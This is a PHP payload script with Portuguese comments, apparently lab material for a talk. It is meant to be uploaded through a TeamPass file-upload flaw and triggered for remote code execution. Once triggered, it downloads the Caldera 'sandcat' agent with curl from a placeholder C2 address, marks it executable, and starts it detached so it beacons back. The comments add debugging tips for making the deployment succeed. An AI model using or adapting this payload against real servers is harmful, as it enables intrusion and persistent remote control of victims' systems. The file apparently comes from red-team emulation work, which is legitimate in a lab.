<?php
/*
 * sandcat_deploy.php — deploy do agente SANDCAT (54ndc47) via RCE do TeamPass.
 * Lab BSDCorp — material de palestra. Fonte: teste proprio, laboratorio, 2026-10-31.
 *
 * Cadeia: upload (POST /sources/upload.files.php) -> trigger (GET /files/<este>.php).
 * A pasta /var/www/html/files/ do TeamPass e servida como PHP => RCE.
 *
 * ANTES DE USAR: troque CALDERA_IP abaixo pelo endereco do seu Caldera (no lab criado
 * pelo lab.sh: 192.168.77.10). No lab original da palestra as redes do FreeBSD e da
 * BSDCorp eram isoladas e o contato passava por um relay socat no host (secoes 5-6 do
 * docs/config_caldera_troubleshooting.md); no lab automatizado as duas VMs dividem a
 * mesma rede e o agente fala direto com o Caldera.
 *
 * Contato HTTP (default do sandcat), flag -server, sem socket tcp (nao e o manx).
 *
 * Restricoes de php-fpm (secao 5), respeitadas aqui:
 *   - sem STDERR (so existe no CLI): usa error_log() + http_response_code()
 *   - caminho absoluto gravavel em /tmp
 *   - agente desacoplado do worker (setsid+nohup+redirect): o sandcat beacona
 *     em loop infinito; sincrono prenderia o worker e a resposta HTTP pra sempre.
 *
 * Pegadinha 1 (2026-10-31): NAO gravar em /tmp/splunkd — esse e o binario
 * do manx que ja esta RODANDO; curl -o sobre ele retorna ETXTBSY ("Text file busy",
 * curl rc=23) e deixa o manx antigo no lugar (filesize = 6033592 = manx.go-linux).
 * Por isso o alvo e um nome unico por execucao.
 *
 * Pegadinha 2 (2026-10-31): a flag de contato do sandcat e -c2 (default "HTTP"),
 * NAO -contact. Passar -contact faz o pacote flag do Go abortar com os.Exit(2)
 * ("flag provided but not defined: -contact") e o agente morre antes de beaconar
 * -> nenhum sandcat registra. HTTP ja e o default, entao nao passamos flag de c2.
 */

$server = "http://CALDERA_IP:8888";              // endereco do Caldera
$agent  = "/tmp/sc_" . bin2hex(random_bytes(3));  // nome unico: evita ETXTBSY vs manx/sandcat em execucao
$group  = "red";                                  // mesmo grupo da operacao

// 1) Download sincrono (rapido) do sandcat-linux direto do Caldera.
$dl = sprintf(
    'curl -s -X POST -H %s -H %s %s -o %s',
    escapeshellarg('file:sandcat.go'),
    escapeshellarg('platform:linux'),
    escapeshellarg($server . '/file/download'),
    escapeshellarg($agent)
);
exec($dl, $out, $rc);

// sandcat.go-linux ~7,37 MB (7368888 B). < 1 MB = erro/HTML, nao o binario.
$size = file_exists($agent) ? filesize($agent) : 0;
if ($rc !== 0 || $size < 1000000) {
    error_log("sandcat download falhou rc=$rc size=$size server=$server");
    http_response_code(502);
    echo "download_failed rc=$rc size=$size";
    exit;
}

chmod($agent, 0755);

// 2) Sobe o agente DESACOPLADO do worker php-fpm (nova sessao, fds fechados).
//    SEM flag de contato: HTTP e o default do sandcat (flag seria -c2, nao -contact).
$run = sprintf(
    'setsid nohup %s -server %s -group %s >/dev/null 2>&1 < /dev/null &',
    escapeshellarg($agent),
    escapeshellarg($server),
    escapeshellarg($group)
);
exec($run);

http_response_code(200);
echo "ok";
